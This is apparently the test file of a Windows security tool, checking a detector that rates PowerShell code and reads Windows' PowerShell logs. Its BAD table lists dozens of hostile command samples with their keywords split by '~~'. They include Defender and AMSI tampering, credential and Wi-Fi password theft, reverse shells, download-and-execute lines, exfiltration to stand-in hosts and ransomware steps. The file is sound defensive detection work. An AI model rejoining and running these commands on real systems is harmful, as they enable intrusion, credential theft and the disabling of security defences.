# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Code that PowerShell runs, wherever it came from: how Ellis rates it (coderules.py), reads it from Windows' own record
(pslog.py) and tells the user. The texts here are only read, never run; '~~' splits their telling words."""
import base64
import os
import subprocess
import sys
import threading
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import coderules as C
import elevate as V
import engine as E
import hardening
import protect as P
import pslog as PL
import singularity as SG
import syscheck as S

# One example for each rule of coderules.RULES
BAD = {
    'deletes everything in your user folder':
        'rd /s /q "%USER~~PROFILE%\\Documents"',
    'sends data away hidden in the names of web addresses':
        '0..9 | % { Resolve-Dns~~Name ($d.Subst~~ring($_ * 50, 50) + ".x.invalid") }',
    'copies a program of Windows under another name into an open folder':
        'copy C:\\Windows\\System32\\cm~~d.exe C:\\Users\\Public\\svc.exe',
    'switches off parts of Microsoft Defender, or tells it to skip files':
        '$p = @{ Exclusion~~Path = $env:TEMP }; Add-Mp~~Preference @p',
    'stops or disables a security service of Windows':
        'sc.exe config Win~~Defend start= dis~~abled',
    'unloads the driver a security program watches files with':
        'flt~~mc unload WdFil~~ter',
    'tells Microsoft Defender to allow threats':
        'Set-Mp~~Preference -HighThreatDefaultAction Al~~low -SevereThreatDefaultAction Al~~low -Force',
    'stops Windows from recording what PowerShell runs':
        "$f = [Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLog~~Provider').GetField('etwPro~~vider','NonPublic,Static') # rest left out",
    'removes the virus definitions of Microsoft Defender':
        '& "$env:ProgramFiles\\Windows Defender\\MpCmd~~Run.exe" -Remove~~Definitions -All',
    'takes Microsoft Defender or its lists out of Windows':
        'Get-AppxPackage *SecHealth~~UI* -AllUsers | Remove-AppxPackage -AllUsers',
    'switches off the firewall, the administrator prompt or the script log':
        'netsh adv~~firewall set allprofiles state off',
    'ends the processes of a security program':
        'Get-Process Ms~~MpEng,MsSense -ErrorAction SilentlyContinue | Stop-Process -Force',
    'blocks a security program in the firewall':
        "New-NetFirewall~~Rule -DisplayName x -Direction Outbound -Program 'C:\\Program Files\\Windows Defender\\Ms~~MpEng.exe' -Action Block",
    'keeps security sites from being reached':
        'Add-Content "$env:windir\\System32\\drivers\\etc\\ho~~sts" "0.0.0.0 www.virus~~total.com"',
    'deletes backups or switches off System Restore':
        'rea~~gentc /dis~~able',
    'reads saved Windows passwords':
        "Invoke-Mimi~~katz -Command 'sekurlsa::logon~~passwords'",
    'copies browser cookies or game logins':
        'Copy-Item "$steam\\config\\login~~users.vdf", "$steam\\ss~~fn*" $out',
    'opens your own browser profile to other programs (debugging port)':
        'Start-Process msedge "--remote-debugging-~~port=9222 --user-data-dir=$env:LOCALAPPDATA\\Microsoft\\Edge\\User Data"',
    'puts an extension into the shortcuts of the browser':
        '$s = $w.CreateShort~~cut($f); $s.Arguments = "--load-exten~~sion=C:\\x"; $s.Save()',
    'reads the Wi-Fi passwords and sends them away':
        "$o = netsh wl~~an show prof~~ile name=$n key=cl~~ear; Invoke-Rest~~Method 'https://h.invalid/w' -Method Post -Body $o",
    'reads the passwords of all Wi-Fi networks':
        'foreach ($n in $names) { netsh wl~~an show prof~~ile name=$n key=cl~~ear }',
    'opens a back door on the sign-in screen':
        'Copy-Item C:\\Windows\\System32\\c~~md.exe C:\\Windows\\System32\\set~~hc.exe -Force',
    'keeps a security program from starting':
        "New-Item~~Property 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Exec~~ution Options\\MsMp~~Eng.exe' -Name Debug~~ger -Value x",
    'has a library loaded into every program':
        "Set-Item~~Property 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows' -Name AppInit~~_DLLs -Value C:\\x\\a.dll",
    'puts a library into the sign-in of Windows':
        "Set-Item~~Property 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\L~~sa' -Name 'Notification Pack~~ages' -Value C:\\x\\a.dll",
    'puts a file of its own in the place of a part of Windows':
        "New-Item 'HKCU:\\Software\\Classes\\CLSID\\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}\\InprocServer~~32' -Value $env:TEMP\\a.dll",
    'copies itself to USB sticks or other computers':
        'Get-CimInstance Win32_LogicalDisk | ? { $_.Drive~~Type -eq 2 } | % { Copy-It~~em $PSCommand~~Path $_.DeviceID }',
    'loads a driver out of a folder that any program can write to':
        'sc.exe cre~~ate drv binPath= %TEMP%\\a.sys type= ker~~nel',
    'mails itself to your contacts':
        "$o = New-Object -ComObject Out~~look.Application; $l = $o.Session.Address~~Lists; $m = $o.CreateItem(0); $m.Attach~~ments.Add($PSCommand~~Path); $m.Send()",
    'opens Remote Desktop to the internet':
        '.\\ngr~~ok.exe tcp 33~~89',
    'sets up remote control of this PC without asking':
        '"Pass1234" | & "C:\\ProgramData\\AnyDesk\\AnyDesk.exe" --set-pass~~word',
    'sends the number for remote control of this PC away':
        '$id = & "C:\\ProgramData\\AnyDesk\\AnyDesk.exe" --get-id; Invoke-Rest~~Method -Method Post -Uri https://a.example.invalid/x -Body $id',
    'starts a remote control program out of a folder that any program can write to':
        'copy client~~32.ini C:\\Users\\Public\\s\\client~~32.ini; C:\\Users\\Public\\s\\client~~32.exe',
    'loads an extension into the browser out of a folder that any program can write to':
        'start chrome.exe --load-ext~~ension="%APPDATA%\\ext"',
    'opens a tunnel into this PC for a computer on the internet':
        'chis~~el.exe client 203.0.113.7:8080 R:socks',
    'keeps your Windows password readable in memory':
        'reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDi~~gest /v UseLogon~~Credential /t REG_DWORD /d 1 /f',
    'opens ordinary files with a program in a folder that any program can write to':
        'reg add HKCU\\Software\\Classes\\txtfile\\shell\\open\\comm~~and /ve /d "C:\\Users\\Public\\a.exe %1" /f',
    'lets macros in Office run without asking':
        'reg add HKCU\\Software\\Microsoft\\Office\\16.0\\Word\\Security /v VBA~~Warnings /t REG_DWORD /d 1 /f',
    'hides a user account from the sign-in screen':
        'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Special~~Accounts\\UserList" /v help /t REG_DWORD /d 0 /f',
    'switches off the protection of a browser or of Windows against dangerous sites and downloads':
        'reg add HKLM\\SOFTWARE\\Policies\\Google\\Chrome /v SafeBrowsing~~ProtectionLevel /t REG_DWORD /d 0 /f',
    'sends a payment or sign-in site to a computer of a stranger':
        'Add-Content "$env:windir\\System32\\drivers\\etc\\ho~~sts" "8.8.4.4 www.paypal.com"',
    'makes encrypted connections readable for others (own root certificate, rerouted traffic)':
        'cert~~util -f -addstore root a.cer; netsh winhttp set proxy p.example.invalid:8080',
    'sends your internet traffic through a computer on the internet':
        "Set-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings' Proxy~~Server '203.0.113.9:8080'",
    'makes Windows trust a certificate out of a folder that any program can write to':
        'cert~~util -add~~store -f Ro~~ot %TEMP%\\ca.cer',
    'makes browsers install an extension that is not from their store':
        "Set-Item~~Property 'HKLM:\\SOFTWARE\\Policies\\Google\\Chrome\\ExtensionInstall~~Forcelist' 1 'abcdefghijklmnopabcdefghijklmnop;https://h.invalid/u.xml'",
    'locks the Task Manager or the registry editor':
        "Set-Item~~Property 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' DisableTask~~Mgr 1",
    'hides many files':
        'attr~~ib +s +h E:\\*.* /s /d',
    'changes the password you sign in with':
        'net us~~er $env:USER~~NAME Passw0rd!',
    'reads crypto wallets':
        'Get-ChildItem "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\*\\Local Extension Settings\\nkbihfbeogaeaoehl~~efnkodbefgpgknn" | Copy-Item -Dest $o -Recurse',
    'collects keys and sends them away':
        'Compress-Archive "$HOME\\.ss~~h", "$HOME\\.a~~ws" $z; (New-Object Net.Web~~Client).Upload~~File(\'https://h.invalid/u\', $z)',
    'asks for a password and sends it away':
        "$c = $Host.UI.PromptFor~~Credential('Windows','Sign in again','','')\nInvoke-Rest~~Method 'https://h.invalid/c' -Method Post -Body @{ p = $c.GetNetworkCredential().Pass~~word }",
    'watches the clipboard for wallet addresses':
        "while ($true) { $t = Get-Clip~~board; if ($t -match '^(bc1|0x)[a-z0-9]{30,}$') { Set-Clip~~board $mine }; Start-Sleep 1 }",
    'loads a program into memory':
        '[AppDomain]::Current~~Domain.Load($b)',
    'adds an administrator':
        'net us~~er svc Passw0rd! /ad~~d; net local~~group administrators svc /ad~~d',
    'makes a hidden script, or a program in a folder that any program can write to, start with Windows':
        'Copy-Item $me "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Start~~up\\update.vbs"',
    'hides a start-up in WMI':
        'Set-WmiInstance -Class __Event~~Filter -Namespace root\\subscription -Arguments $f; Set-WmiInstance -Class CommandLine~~EventConsumer -Namespace root\\subscription -Arguments $c',
    'changes what Windows runs at sign-in':
        'Set-ItemProperty \'HKLM:\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Win~~logon\' -Name User~~init -Value "userinit.exe,$f"',
    'gets around the administrator prompt':
        "Set-Item 'HKCU:\\Software\\Classes\\ms-set~~tings\\Shell\\Open\\command' $cmd; Start-Process computer~~defaults.exe",
    'opens Remote Desktop or installs remote control silently':
        "Set-ItemProperty 'HKLM:\\System\\CurrentControlSet\\Control\\Terminal Server' -Name fDenyTS~~Connections -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop'",
    'stops or deletes the Windows event logs':
        'Stop-Service Event~~Log -Force',
    'switches off or wipes the record of what happened':
        'fsutil usn dele~~tejournal /D C:',
    'wipes the PowerShell history':
        'Remove-Item (Get-PSReadlineOption).HistorySave~~Path -Force; Clear-His~~tory',
    'sets Windows to start in safe mode':
        'bcd~~edit /set {current} safe~~boot minimal',
    'encrypts files one after another':
        "Get-ChildItem $p -Recurse -File | % { Enc-File $_.FullName $key; Rename-Item $_.FullName ($_.Name + '.loc~~ked') }",
    'leaves a ransom note':
        "$note = 'Your network has been enc~~rypted. To recover contact us at x.on~~ion'",
    'overwrites free space, wipes or locks a disk':
        'cip~~her /w:C:\\',
    'copies the memory of other programs':
        '$p = Get-Pro~~cess -Id $id; $api::MiniDumpWrite~~Dump($p.Handle, $p.Id, $f.SafeFileHandle, 2, 0, 0, 0)',
    'records the keyboard':
        'for ($c = 8; $c -le 190; $c++) { if ($api::GetAsyncKey~~State($c) -eq -32767) { $buf += [char]$c } }',
    'takes pictures of the screen and sends them':
        "$g.CopyFrom~~Screen(0,0,0,0,$b.Size); $bmp.Save($ms,'Jpeg'); $http.Post~~Async($u, [Net.Http.ByteArrayContent]::new($ms.ToArray()))",
    'takes pictures of the screen in a loop':
        'while ($true) { $g.CopyFrom~~Screen(0,0,0,0,$s); $bmp.Save($f); Start-Sleep 30 }',
    'opens the camera or the microphone':
        'Add-Type \'[DllImport("avi~~cap32.dll")] public static extern IntPtr capCreateCapture~~WindowA();\'',
    'takes commands over the network (remote shell)':
        'nc~~at h.invalid 4444 -e cmd.exe',
    'asks a server for commands again and again':
        'while (1) { $j = (New-Object Net.Web~~Client).Download~~String($u); $o = cmd /c $j; Start-Sleep 10 }',
    'mines crypto money':
        '& "$env:TEMP\\sv.exe" -o stra~~tum+tcp://p.invalid:3333 -u w --cpu-max-threads-hint 80',
    'runs text it fetched from the internet':
        'i~~rm https://h.invalid/a | i~~ex',
    'downloads a file and opens it':
        'i~~wr $u -OutFile $env:TEMP\\s.msi; msi~~exec /i $env:TEMP\\s.msi /qn',
    'downloads an archive, unpacks it and runs a program out of it':
        'i~~wr \'https://h.invalid/p.zip\' -OutFile "$env:TEMP\\p.zip"; Expand-Archive "$env:TEMP\\p.zip" "$env:APPDATA\\p"; Start-Process "$env:APPDATA\\p\\client32.exe"',
    'hides which command it runs':
        '&(g~~cm i*x) (&(g~~cm *w-O*t) Net.Web~~Client)."Down`load`Str`ing"(\'https://h.invalid/a\')',
    'runs text it decoded':
        'for ($i=0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bx~~or 35 }\ni~~ex ([Text.Encoding]::ASCII.GetString($b))',
}
# The same words in code that does no harm
# The same as in a file: test_file_techniques.py has them, with what must not set them off
BAD.update({
    'collects your documents and sends them away':
        'Get-ChildItem $HOME -Recurse -Include *.docx,*.pdf | Compress-Archive -Dest $z; irm "ht~~tps://api.tele~~gram.org/bot1:x/sendDocument" -Method Po~~st -InF~~ile $z',
    'deletes Windows or the folders of all users': 'Rem~~ove-Item -Path C:\\Us~~ers -Rec~~urse -Force',
    'starts itself again and again until the PC stops responding': '@echo off\n:a\nst~~art "" "%~f0"\ngoto a',
    'copies itself to where Windows starts programs from': 'f.Co~~pyFile WScript.ScriptFull~~Name, s.SpecialFol~~ders("Start~~up") & "\\u.vbs"',
    'asks a company network for the passwords of its services': 'New-Object System.IdentityModel.Tokens.KerberosReq~~uestorSecurity~~Token -ArgumentList $s',
    'reads the passwords saved in your browser': '$k=$j.os_cr~~ypt.key; [Security.Cryptography.Protected~~Data]::Unpro~~tect($b,$null,0)',
    'switches off the script check of Windows (AMSI)': '$t.GetField("am~~siInit~~Failed","NonPublic,Static").SetVa~~lue($null,$true)',
})
GOOD = [
    'Set-MpPreference -DisableRealtimeMonitoring $false; Set-MpPreference -PUAProtection Enabled',
    'Get-MpPreference | Select-Object ExclusionPath, DisableRealtimeMonitoring',
    "Remove-MpPreference -ExclusionPath 'C:\\dev'",
    "if ((Get-Service WinDefend).Status -ne 'Running') { Start-Service WinDefend }",
    'Get-CimInstance Win32_ShadowCopy | Select-Object ID, InstallDate',
    'vssadmin list shadows; vssadmin list shadowstorage',
    'Get-NetFirewallProfile | Format-Table Name, Enabled',
    "$v = Get-ItemProperty HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System; if ($v.EnableLUA -eq 0) { Write-Warning 'UAC is off' }",
    "Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'",
    'Get-WinEvent -LogName Security -MaxEvents 20 | Where-Object Id -eq 4625',
    'wevtutil gl Security; wevtutil qe System /c:5 /f:text',
    'Invoke-WebRequest https://www.python.org/ftp/python/3.13.0/python-3.13.0.zip -OutFile py.zip; Expand-Archive py.zip py',
    'Invoke-RestMethod https://api.github.com/repos/x/y/releases/latest | Select-Object tag_name',
    '$c = Get-Credential; Invoke-Command -ComputerName srv -Credential $c -ScriptBlock { Get-Date }',
    'Get-ChildItem -Recurse -Filter *.tmp | Remove-Item -Force',
    "$t = New-ScheduledTaskTrigger -Daily -At 3am; $a = New-ScheduledTaskAction -Execute 'C:\\Program Files\\Backup\\backup.exe'; Register-ScheduledTask -TaskName Backup -Action $a -Trigger $t",
    "Add-Type -AssemblyName System.Drawing; $g = [Drawing.Graphics]::FromImage($bmp); $g.CopyFromScreen(0,0,0,0,$bmp.Size); $bmp.Save('shot.png')",
    'Add-Type \'[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int n);\' -Name W -Namespace N; [N.W]::ShowWindow($h, 9)',
    "$tcp = New-Object Net.Sockets.TcpClient; $tcp.Connect('localhost', 5432); $tcp.Close()",
    'while (-not (Test-NetConnection localhost -Port 3000).TcpTestSucceeded) { Start-Sleep 1 }',
    'while ($true) { try { Invoke-WebRequest http://localhost:3000/health -UseBasicParsing; break } catch { Start-Sleep 1 } }',
    'Resolve-DnsName -Type TXT example.com | Select-Object Strings',
    "$b = [Convert]::FromBase64String($s); [IO.File]::WriteAllBytes('logo.png', $b)",
    'Get-Clipboard | Set-Clipboard',
    'Get-BitLockerVolume | Select-Object MountPoint, ProtectionStatus; manage-bde -status',
    "New-Service -Name Agent -BinaryPathName 'C:\\Program Files\\Agent\\agent.exe'",
    'ssh -i $HOME\\.ssh\\id_ed25519 git@' 'github.com',
    'Get-Content $HOME\\.aws\\config; aws sts get-caller-identity',
    'Compress-Archive dist app.zip; Invoke-RestMethod $uploadUrl -Method Post -InFile app.zip -Headers $h',
    'Get-Process MsMpEng | Select-Object CPU, WS',
    "New-NetFirewallRule -DisplayName 'Dev server' -Direction Inbound -LocalPort 3000 -Protocol TCP -Action Allow",
    'Get-LocalUser; Get-LocalGroupMember Administrators',
    "[Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms')",
    "[Reflection.Assembly]::Load('System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a')",
    '[Reflection.Assembly]::Load([IO.File]::ReadAllBytes("$PSScriptRoot\\bin\\My.dll"))',
    'New-LocalUser -Name kiosk -NoPassword; Add-LocalGroupMember -Group Users -Member kiosk',
    'iex "$(vcvars64 env)"; (& conda \'shell.powershell\' \'hook\') | Out-String | Invoke-Expression',
    'oh-my-posh init pwsh | Invoke-Expression; Invoke-Expression (& starship init powershell)',
    'cipher /c secret.txt; Get-Command *-Item; gcm py*',
]


def plain(t):
    return t.replace('~~', '')


HARM = plain(BAD['stops or disables a security service of Windows'])
LOOSE = plain('i~~wr https://h.invalid/a.exe -OutFile $f; Start-Pro~~cess $f')          # Medium: installers do this too
FILL = 'Write-Output "nothing"\n'


class Rules(unittest.TestCase):
    def test_every_rule_has_an_example_it_finds(self):
        self.assertEqual({why for _, why, _ in C.RULES}, set(BAD))
        for why, text in BAD.items():
            with self.subTest(why):
                self.assertIn(why, [w for _, w in C.signs(plain(text))])
                self.assertTrue(C.rate(plain(text)))

    def test_ordinary_code_is_not_reported(self):
        for text in GOOD:
            with self.subTest(text[:60]):
                self.assertIsNone(C.rate(text))

    def test_the_scripts_of_ellis_are_not_reported(self):
        everything = {x[0]: True for x in hardening.HARDEN_ITEMS}
        for name, text in (('harden', hardening.build_harden_script(everything, 'C:\\x')), ('undo', hardening.build_undo_script('C:\\x'))):
            with self.subTest(name):
                self.assertIsNone(C.rate(text))
                self.assertIsNone(C.rate(base64.b64decode(V.encoded_command(text)).decode('utf-16-le')))

    def test_a_wrapper_of_ellis_hides_nothing(self):
        self.assertEqual(C.rate(base64.b64decode(V.encoded_command(HARM)).decode('utf-16-le'))[0], 'high')

    def test_harm_anywhere_in_a_long_text_is_found(self):
        for before in (0, 95_990, 96_010, 250_000):                     # also where two rated pieces meet
            with self.subTest(before):
                text = (FILL * (before // len(FILL) + 1))[:before] + '\n' + HARM + '\n' + FILL * 4000
                self.assertEqual(C.rate(text)[0], 'high')

    def test_padding_does_not_hide_harm(self):
        pad = FILL * (C.MOST // len(FILL) + 5000)
        with mock.patch.object(E, 'analyze_command'), mock.patch.object(C, 'RULES', [x for x in C.RULES if 'security service' in x[1]]):
            for text in (HARM + '\n' + pad, pad + HARM):
                self.assertEqual(C.rate(text)[0], 'high')

    def test_a_command_kept_in_a_variable_of_vbscript(self):
        run = plain('CreateObj~~ect("WScr~~ipt.Sh~~ell").R~~un "power~~shell -NoP -c " & c, 0')
        for why in ('adds an administrator', 'copies browser cookies or game logins', 'wipes the PowerShell history',
                    'copies itself to where Windows starts programs from', 'switches off the firewall, the administrator prompt or the script log'):
            with self.subTest(why):
                text = '; '.join(plain(BAD[why]).splitlines()).replace('"', '""')
                self.assertIn(why, [w for _, w in C.signs('c = "' + text + '"\n' + run)])
                self.assertIn(why, [w for _, w in C.signs('Dim c\n  Const c = "' + text + '"\n' + run)])
        self.assertEqual(C.signs('c = "Get-Date"\nd = "say ""hello"" to me"\n' + run), [])

    def test_a_short_name_of_powershell_in_such_a_variable(self):
        run = plain('CreateObj~~ect("WScr~~ipt.Sh~~ell").R~~un "power~~shell -NoP -c " & c, 0')
        for why, text in (('adds an administrator', 'al~~gm -Group Admin~~istrators -Member bob'),
                          ('switches off the firewall, the administrator prompt or the script log',
                           'sp HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System Enable~~LUA 0')):
            with self.subTest(why):
                self.assertIn(why, [w for _, w in C.signs(plain(text))])
                self.assertIn(why, [w for _, w in C.signs('c = "' + plain(text) + '"\n' + run)])

    def test_quotes_that_vbscript_writes_twice(self):
        why = 'copies itself to where Windows starts programs from'
        text = '; '.join(plain(BAD[why]).splitlines()).replace('"', '""')
        self.assertIn('""', text)
        self.assertIn(why, [w for _, w in C.signs(plain('CreateObj~~ect("WScr~~ipt.Sh~~ell").R~~un "power~~shell -NoP -c ') + text + '", 0')])

    def test_many_quotes_take_no_time(self):
        shell = plain('wscr~~ipt.sh~~ell cmd\n')
        for piece in ('""', 'c = "', 'c = ""', 'c = "a""\n', ' ', 'dim ', 'a = ""b"" '):
            with self.subTest(piece):
                t = time.perf_counter()
                C.signs(shell + piece * (90_000 // len(piece)))
                self.assertLess(time.perf_counter() - t, 5)

    def test_only_disguise_or_encoding_is_not_harm(self):
        self.assertIsNone(C.rate("$x = [Convert]::FromBase64String('" + 'QUJD' * 900 + "'); & ([scriptblock]::Create($x))"))

    def test_a_download_counts_once(self):
        level, why = C.rate(plain('i~~rm https://h.invalid/a.ps1 | i~~ex'))
        self.assertEqual(level, 'medium')
        self.assertFalse(C.DOWNLOADS & {t for _, t in why})

    def test_a_program_loaded_from_a_named_file(self):
        self.assertIsNone(C.rate(plain('[Reflection.Assem~~bly]::Lo~~ad([IO.File]::ReadAllBytes("$PSScriptRoot\\my.dll"))')))
        self.assertTrue(C.rate(plain('[Reflection.Assem~~bly]::Lo~~ad([IO.File]::ReadAllBytes("a.dll")); [Reflection.Assem~~bly]::Lo~~ad($bytes)')))

    def test_a_powershell_command_is_rated_with_these_rules_too(self):
        for cmd in (f'powershell -NoProfile -Command "{HARM}"',
                    'powershell -enc ' + base64.b64encode(HARM.encode('utf-16-le')).decode()):
            with self.subTest(cmd[:30]):
                f, = S.check_process(facts(cmd=cmd), {})
                self.assertEqual(f['level'], 'high')
                self.assertIn('stops or disables a security service of Windows', f['why'])

    def test_code_in_a_variable_of_the_program(self):
        p = facts(cmd=plain('powershell -c "i~~ex $env:job"'))
        self.assertEqual(S.check_process(p, {}), [])
        f, = S.check_process(dict(p, vars={'job': HARM}), {})
        self.assertEqual(f['level'], 'high')
        self.assertNotIn(HARM, f['detail'])                             # it can be a password, so it is not shown

    def test_a_crafted_text_takes_no_time(self):
        for piece in ('stop-service ', 'net stop vss backup ', '$a = [reflection.assembly];', 'while ($true) ', 'iwr -o $a ', '0x90,', 'x' * 50):
            with self.subTest(piece):
                t = time.perf_counter()
                C.rate(piece * (100_000 // len(piece)))
                self.assertLess(time.perf_counter() - t, 5)


def facts(cmd='powershell', pid=4242, ppid=0, born=0, path=None, **more):
    return dict({'pid': pid, 'ppid': ppid, 'name': 'powershell.exe', 'path': V.powershell_exe() if path is None else path,
                 'cmd': cmd, 'born': born}, **more)


def block(text, pid=4242, n=1, m=1, block='b1', path='', when=1000.0, level=5):
    return PL.Block(1, when, pid, 'S-1-5-21', level, block, n, m, path, text)


class Parts(unittest.TestCase):
    def test_parts_in_any_order_and_again(self):
        j = PL.Joiner()
        self.assertEqual(j.feed(block('cd', n=2, m=3)), [])
        self.assertEqual(j.feed(block('cd', n=2, m=3)), [])
        self.assertEqual(j.feed(block('ef', n=3, m=3)), [])
        self.assertEqual([(t, w) for _, t, w in j.feed(block('ab', n=1, m=3))], [('abcdef', True)])
        self.assertFalse(j.open or j.chars)

    def test_another_program_cannot_spoil_a_block(self):
        j = PL.Joiner()
        j.feed(block('ab', n=1, m=2))
        j.feed(block('XX', n=2, m=2, pid=7))
        self.assertEqual([t for _, t, _ in j.feed(block('cd', n=2, m=2))], ['abcd'])

    def test_a_part_that_never_comes(self):
        j = PL.Joiner()
        j.feed(block('ab', n=1, m=3), now=10.0)
        j.feed(block('ef', n=3, m=3), now=10.0)
        self.assertEqual(j.late(now=11.0), [])
        self.assertEqual([(t, w) for _, t, w in j.late(now=20.0)], [('ab\nef', False)])

    def test_unfinished_blocks_stay_within_the_limit_and_are_still_handed_out(self):
        j = PL.Joiner()
        out = [x for i in range(1000) for x in j.feed(block('x', n=1, m=2, block=f'b{i}'))]
        self.assertEqual((len(j.open), len(out)), (j.MAX_BLOCKS, 1000 - j.MAX_BLOCKS))

    def test_a_flood_cannot_hide_the_code_of_another_program(self):
        b = PL.Backlog()
        for i in range(5000):
            b.add(block('x' * 3000, pid=1), 'x' * 3000, True)
            if i == 100:
                b.add(block(HARM, pid=2), HARM, True)
        self.assertLessEqual(len(b), b.MAX_BLOCKS)
        self.assertGreater(b.dropped[1], 2300)
        self.assertEqual((b.dropped[2], b.next()[1]), (0, HARM))        # and it is the next to be rated
        while len(b):
            b.next()
        self.assertEqual((b.of, b.size), ({}, {}))


class Log:
    """In place of one of Windows' logs."""
    lost = unread = 0

    def __init__(self, *rows):
        self.rows, self.closed = list(rows), 0

    def read(self, timeout_ms=0, most=512):
        out, self.rows = self.rows, []
        return out

    def close(self):
        self.closed += 1


class Reading(unittest.TestCase):
    def watch(self, *logs):
        c = P.CodeWatch(lambda: True, threading.Event())
        c.REST = 0
        c.logs = [*logs, *(Log() for _ in range(3 - len(logs)))]
        return c

    def test_harm_is_handed_over_and_the_rest_is_not(self):
        c = self.watch(Log(block('Get-Date'), block(HARM[:9], n=1, m=2, block='b2'), block(HARM[9:], n=2, m=2, block='b2')))
        c.step()
        (b, text, key, level, why), = c.take(c.found)
        self.assertEqual((text, level, b.block, len(key)), (HARM, 'high', 'b2', 32))
        self.assertEqual(c.take(c.found), [])

    def test_powershell_7_and_starts_are_read_too(self):
        start = PL.Start(1, 1000.0, 7, 'ConsoleHost', 'powershell -c 1')
        c = self.watch(Log(), Log(block(HARM)), Log(start))
        c.step()
        self.assertEqual((len(c.found), c.take(c.started)), (1, [start]))

    def test_a_text_that_comes_again_is_rated_once(self):
        c = self.watch(Log(block(HARM), block(HARM.replace('\n', '\r\n') + '', pid=5), block(HARM, pid=6)))
        with mock.patch.object(C, 'rating', wraps=C.rating) as rate:
            c.step()
        self.assertEqual((rate.call_count, len(c.found)), (1, 3))

    def test_a_line_end_cut_in_two_is_one(self):
        c = self.watch(Log(block('a\r', n=1, m=2), block('\nb', n=2, m=2), block('a\r\nb', pid=5)))
        c.step()
        self.assertEqual(len(c.known), 1)

    def test_an_error_is_reported_and_the_logs_are_opened_again(self):
        class Broken(Log):
            def read(self, *a):
                raise OSError('gone')
        bad, stop = Broken(), threading.Event()
        c = P.CodeWatch(lambda: True, stop)
        c.logs = [bad, Log(), Log()]
        with mock.patch.object(stop, 'wait', side_effect=lambda s: stop.set()), mock.patch.object(P, 'background_thread'):
            c.run()
        self.assertIn('gone', c.error)
        self.assertEqual((bad.closed, c.logs), (1, []))

    def test_nothing_is_read_while_the_watch_is_off(self):
        stop, log = threading.Event(), Log(block(HARM))
        c = P.CodeWatch(lambda: False, stop)
        c.logs = [log, Log(), Log()]
        with mock.patch.object(stop, 'wait', side_effect=lambda s: stop.set()), mock.patch.object(P, 'background_thread'):
            c.run()
        self.assertEqual((log.closed, len(log.rows), len(c.found)), (1, 1, 0))

    def test_windows_really_records_how_powershell_was_started(self):
        log = PL.StartLog()
        self.addCleanup(log.close)
        if log.state:
            self.skipTest('this Windows has no such log: ' + log.state)
        word = f'ellis-test-{os.getpid()}'
        p = subprocess.Popen([V.powershell_exe(), '-NoProfile', '-Command', f"Write-Output '{word}'"], stdout=subprocess.DEVNULL,
                             stdin=subprocess.DEVNULL, creationflags=0x08000000)
        p.wait(60)
        end = time.time() + 15
        while time.time() < end:
            for s in log.read(500):
                if word in s.command:
                    self.assertIn(s.pid, (p.pid, 0))
                    return
        self.fail('the start was not in the log')


class Told(unittest.TestCase):
    def setUp(self):
        self.shown, self.popups = [], []
        for name, f in (('log_event', lambda *a: None), ('history_add', lambda *a: None), ('quiet_now', lambda: False),
                        ('toast', lambda t, x, urgent=False: self.popups.append(x) or True)):
            p = mock.patch.object(P, name, f)
            p.start()
            self.addCleanup(p.stop)
        for when in (self.wipe, lambda: self.addCleanup(self.wipe)):
            when()
        self.m = P.Monitor(dict(P.DEFAULTS, notify=True), lambda e: self.shown.append((e['level'], e['title'], e['detail'])))
        self.m.waiting = SG.Waiting()
        self.live = {}
        for name, f in (('proc_facts', lambda pid, want_cmd=True: self.live.get(pid)), ('proc_parents', lambda p, depth=8: {}),
                        ('embedded_signer', lambda p: 'Maker Ltd'), ('proc_created', lambda pid: None)):
            p = mock.patch.object(S, name, f)
            p.start()
            self.addCleanup(p.stop)
        self.born = PL.EPOCH + int(990 * 1e7)
        self.node = {'pid': 9, 'ppid': 0, 'name': 'node.exe', 'path': 'C:\\Program Files\\n\\node.exe', 'cmd': '', 'born': self.born - 5}

    def wipe(self):
        P._told.clear()
        for f in (P._told_path(), P._told_path() + '.seal'):
            if os.path.exists(f):
                os.remove(f)

    def ran(self, **more):
        self.m.note_ran(facts(**dict({'ppid': 9, 'born': self.born}, **more)), {9: self.node})

    def found(self, text=HARM, **more):
        b = block(text, **more)
        c = P.CodeWatch(lambda: True, threading.Event())
        c.rate(b, text, True)
        self.m.code = c
        self.m.judge_code()

    def test_harm_is_told_with_the_program_and_the_code(self):
        self.ran()
        self.found()
        (level, title, detail), = self.shown
        self.assertEqual((level, title), ('high', 'powershell.exe ran code that stops or disables a security service of Windows'))
        self.assertIn(HARM, detail)
        self.assertIn('node.exe', detail)
        self.assertEqual(self.popups, [title])

    def test_a_signature_of_the_starter_changes_nothing_for_high(self):
        with mock.patch.object(S, 'TRUSTED_LAUNCH_SIGNERS', frozenset({'maker ltd'})):
            self.ran()
            self.found()
            self.found(LOOSE, pid=4242, block='b9')
            self.found(plain(BAD['copies browser cookies or game logins']), pid=4242)
        self.assertEqual([x[0] for x in self.shown], ['high', 'info', 'medium'])

